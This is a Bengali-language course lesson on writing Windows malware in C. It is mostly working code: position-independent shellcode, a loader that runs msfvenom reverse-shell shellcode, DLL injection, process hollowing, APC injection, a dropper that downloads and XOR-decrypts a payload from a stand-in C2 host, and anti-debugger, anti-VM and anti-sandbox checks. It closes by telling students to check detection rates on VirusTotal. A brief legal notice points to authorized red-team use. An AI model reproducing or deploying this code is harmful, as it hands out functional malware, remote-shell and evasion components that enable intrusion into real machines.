# ক্লাস ০৯: Malware Development in C — Shellcode, Loader, Dropper 🦠

> **লেভেল:** Elite | **পূর্বশর্ত:** C programming, Windows API, x64 Assembly basics

---

## 🎯 এই ক্লাসে যা শিখব

- Position-independent shellcode লেখা
- Process injection techniques (classic → modern)
- Reflective DLL injection
- Dropper ও stager architecture
- Anti-analysis techniques
- Memory-only execution (fileless malware)

---

## ⚠️ Legal Notice

> এই জ্ঞান শুধুমাত্র **authorized Red Team** operations, malware analysis, ও defensive security-র জন্য। Unauthorized use সম্পূর্ণ অবৈধ।

---

## 🐚 Shellcode Fundamentals

### Position-Independent Shellcode

```nasm
; x64 PIC (Position Independent)
; কোনো absolute address নেই — যেকোনো জায়গায় চলতে পারবে

bits 64

; PEB থেকে kernel32.dll base address বের করুন
shellcode:
    ; R12 = Kernel32 base address
    xor     rcx, rcx
    mov     rcx, [gs:rcx+60h]   ; PEB
    mov     rcx, [rcx+18h]      ; PEB.Ldr
    mov     rcx, [rcx+20h]      ; InMemoryOrderModuleList
    mov     rcx, [rcx]          ; Flink (ntdll)
    mov     rcx, [rcx]          ; Flink (kernel32)
    mov     r12, [rcx+20h]      ; DllBase = kernel32.dll

    ; Export table থেকে WinExec খুঁজুন
    ; ... (hash-based function resolution)

find_function:
    ; Function name এর hash compare করুন
    mov     r13, r12
    mov     eax, [r13+3Ch]      ; e_lfanew
    add     r13, rax            ; NT header
    mov     eax, [r13+88h]      ; Export table RVA
    add     r13, rax            ; Export table
    ; ... function resolution loop

exec_cmd:
    lea     rcx, [rel cmd]      ; command
    push    1
    pop     rdx                 ; uCmdShow = SW_SHOWNORMAL
    call    r14                 ; WinExec

    xor     rcx, rcx
    call    r15                 ; ExitProcess(0)

cmd:    db "cmd.exe", 0
```

### Shellcode Wrapper in C

```c
#include <windows.h>
#include <stdio.h>

// msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f c
unsigned char shellcode[] = {
    0xfc, 0x48, 0x83, 0xe4, 0xf0, 0xe8, 0xcc, 0x00, /* ... */
};

int main() {
    // RWX memory allocate করুন
    LPVOID exec_mem = VirtualAlloc(
        NULL,
        sizeof(shellcode),
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );

    // Shellcode copy করুন
    memcpy(exec_mem, shellcode, sizeof(shellcode));

    // Execute করুন
    ((void(*)())exec_mem)();

    return 0;
}
```

---

## 💉 Process Injection Techniques

### 1. Classic DLL Injection

```c
#include <windows.h>
#include <tlhelp32.h>

BOOL InjectDLL(DWORD pid, const char* dllPath) {
    HANDLE hProcess = OpenProcess(
        PROCESS_VM_WRITE | PROCESS_VM_OPERATION |
        PROCESS_CREATE_THREAD, FALSE, pid
    );

    if (!hProcess) return FALSE;

    // Target process এ DLL path লিখুন
    SIZE_T pathLen = strlen(dllPath) + 1;
    LPVOID remoteMem = VirtualAllocEx(hProcess, NULL, pathLen,
                                       MEM_COMMIT, PAGE_READWRITE);
    WriteProcessMemory(hProcess, remoteMem, dllPath, pathLen, NULL);

    // LoadLibraryA কে remote thread হিসেবে চালান
    HANDLE hThread = CreateRemoteThread(
        hProcess, NULL, 0,
        (LPTHREAD_START_ROUTINE)LoadLibraryA,
        remoteMem, 0, NULL
    );

    WaitForSingleObject(hThread, INFINITE);

    CloseHandle(hThread);
    VirtualFreeEx(hProcess, remoteMem, 0, MEM_RELEASE);
    CloseHandle(hProcess);

    return TRUE;
}
```

### 2. Process Hollowing (RunPE)

```c
// Legitimate process শুরু করুন (suspended)
// তারপর memory unmapping করে আমাদের code বসান

BOOL ProcessHollowing(const char* targetExe, LPVOID payloadBuf) {
    STARTUPINFO si = {sizeof(si)};
    PROCESS_INFORMATION pi;

    // Suspended process তৈরি করুন
    CreateProcess(targetExe, NULL, NULL, NULL, FALSE,
                  CREATE_SUSPENDED, NULL, NULL, &si, &pi);

    // Target এর PEB থেকে image base পড়ুন
    CONTEXT ctx;
    ctx.ContextFlags = CONTEXT_FULL;
    GetThreadContext(pi.hThread, &ctx);

    PVOID pebAddr;
    ReadProcessMemory(pi.hProcess, (PVOID)(ctx.Rdx + 0x10),
                     &pebAddr, sizeof(PVOID), NULL);

    // Hollow করুন
    NtUnmapViewOfSection(pi.hProcess, pebAddr);

    // Payload inject করুন
    PIMAGE_NT_HEADERS ntHeader = GetNTHeader(payloadBuf);
    LPVOID remoteBase = VirtualAllocEx(
        pi.hProcess, (PVOID)ntHeader->OptionalHeader.ImageBase,
        ntHeader->OptionalHeader.SizeOfImage,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE
    );

    // Sections লিখুন
    WritePayloadSections(pi.hProcess, remoteBase, payloadBuf);

    // Context update করুন ও resume করুন
    ctx.Rcx = (DWORD64)remoteBase + ntHeader->OptionalHeader.AddressOfEntryPoint;
    SetThreadContext(pi.hThread, &ctx);
    ResumeThread(pi.hThread);

    return TRUE;
}
```

### 3. APC Queue Injection

```c
// Alertable thread-এ APC queue করুন
// Thread WaitForSingleObjectEx, SleepEx, etc. call করলে execute হবে

BOOL APCInjection(DWORD pid, LPVOID shellcode, SIZE_T size) {
    // সব threads খুঁজুন
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    THREADENTRY32 te = {sizeof(te)};

    Thread32First(hSnap, &te);
    do {
        if (te.th32OwnerProcessID == pid) {
            HANDLE hProcess = OpenProcess(
                PROCESS_VM_WRITE | PROCESS_VM_OPERATION, FALSE, pid
            );

            // Shellcode লিখুন
            LPVOID mem = VirtualAllocEx(hProcess, NULL, size,
                                         MEM_COMMIT, PAGE_EXECUTE_READWRITE);
            WriteProcessMemory(hProcess, mem, shellcode, size, NULL);

            // Thread-এ APC queue করুন
            HANDLE hThread = OpenThread(THREAD_SET_CONTEXT, FALSE,
                                         te.th32ThreadID);
            QueueUserAPC((PAPCFUNC)mem, hThread, 0);

            CloseHandle(hThread);
            CloseHandle(hProcess);
        }
    } while (Thread32Next(hSnap, &te));

    CloseHandle(hSnap);
    return TRUE;
}
```

---

## 🏗️ Dropper Architecture

```
Stage 1 (Dropper/Downloader):
    ↓ HTTPS/DNS to C2
    Downloads encrypted Stage 2

Stage 2 (Loader):
    ↓ Decrypts payload
    Injects into legitimate process

Stage 3 (Payload/Implant):
    ↓ Persistent backdoor
    Connects back to C2
    Executes commands
```

```c
// Encrypted payload dropper
#include <windows.h>
#include <winhttp.h>  // link: winhttp.lib

LPVOID DownloadAndDecrypt(const wchar_t* url, DWORD* size) {
    // 1. HTTPS download
    HINTERNET hSession = WinHttpOpen(
        L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
        NULL, NULL, 0
    );
    HINTERNET hConnect = WinHttpConnect(hSession, L"c2.example.com",
                                         INTERNET_DEFAULT_HTTPS_PORT, 0);
    HINTERNET hRequest = WinHttpOpenRequest(
        hConnect, L"GET", L"/payload",
        NULL, NULL, NULL, WINHTTP_FLAG_SECURE
    );

    WinHttpSendRequest(hRequest, NULL, 0, NULL, 0, 0, 0);
    WinHttpReceiveResponse(hRequest, NULL);

    // Download buffer
    LPVOID buffer = HeapAlloc(GetProcessHeap(), 0, 1024*1024);
    DWORD bytesRead = 0, totalBytes = 0;

    while (WinHttpReadData(hRequest, (LPBYTE)buffer + totalBytes,
                           1024, &bytesRead) && bytesRead > 0)
        totalBytes += bytesRead;

    // 2. XOR decrypt
    char key[] = {0x41, 0x42, 0x43, 0x44};
    for (DWORD i = 0; i < totalBytes; i++)
        ((BYTE*)buffer)[i] ^= key[i % sizeof(key)];

    *size = totalBytes;
    return buffer;
}
```

---

## 🔍 Anti-Analysis Techniques

```c
// 1. Timing check (Debugger slows things down)
BOOL CheckDebugger() {
    // Method 1: IsDebuggerPresent
    if (IsDebuggerPresent()) return TRUE;

    // Method 2: Timing check
    DWORD start = GetTickCount();
    Sleep(100);
    DWORD elapsed = GetTickCount() - start;
    if (elapsed > 500) return TRUE;  // Debugger/VM slowed it down

    // Method 3: Heap flag check
    PPROCESS_HEAP_ENTRY heapInfo = (PPROCESS_HEAP_ENTRY)
        (*(PDWORD_PTR)(__readgsqword(0x60) + 0x30));  // PEB.ProcessHeap
    // NtGlobalFlag check

    return FALSE;
}

// 2. VM Detection
BOOL IsVirtualMachine() {
    // CPUID check
    int cpuInfo[4];
    __cpuid(cpuInfo, 1);
    // ECX bit 31: Hypervisor
    if (cpuInfo[2] >> 31 & 1) return TRUE;

    // Registry check
    HKEY hKey;
    if (RegOpenKeyEx(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\VMware, Inc.\\VMware Tools",
        0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        return TRUE;
    }

    return FALSE;
}

// 3. Sandbox detection
BOOL IsSandbox() {
    // Recent files check
    // Mouse movement check
    // Username check (common sandbox: "user", "admin", "John")
    char username[256];
    DWORD size = sizeof(username);
    GetUserNameA(username, &size);

    const char* sandboxUsers[] = {"user", "sandbox", "virus", "malware"};
    for (int i = 0; i < 4; i++) {
        if (_stricmp(username, sandboxUsers[i]) == 0) return TRUE;
    }

    // Disk size < 100GB → likely sandbox
    ULARGE_INTEGER totalBytes;
    GetDiskFreeSpaceEx("C:\\", NULL, &totalBytes, NULL);
    if (totalBytes.QuadPart < (ULONGLONG)100 * 1024 * 1024 * 1024) return TRUE;

    return FALSE;
}
```

---

## ✅ চেকলিস্ট

- [ ] Custom shellcode লিখেছি (PIC)
- [ ] DLL injection lab সম্পন্ন করেছি
- [ ] Process Hollowing implement করেছি
- [ ] APC injection test করেছি
- [ ] Dropper architecture বুঝেছি
- [ ] Anti-analysis techniques implement করেছি
- [ ] VirusTotal-এ test করেছি (detection rate দেখেছি)
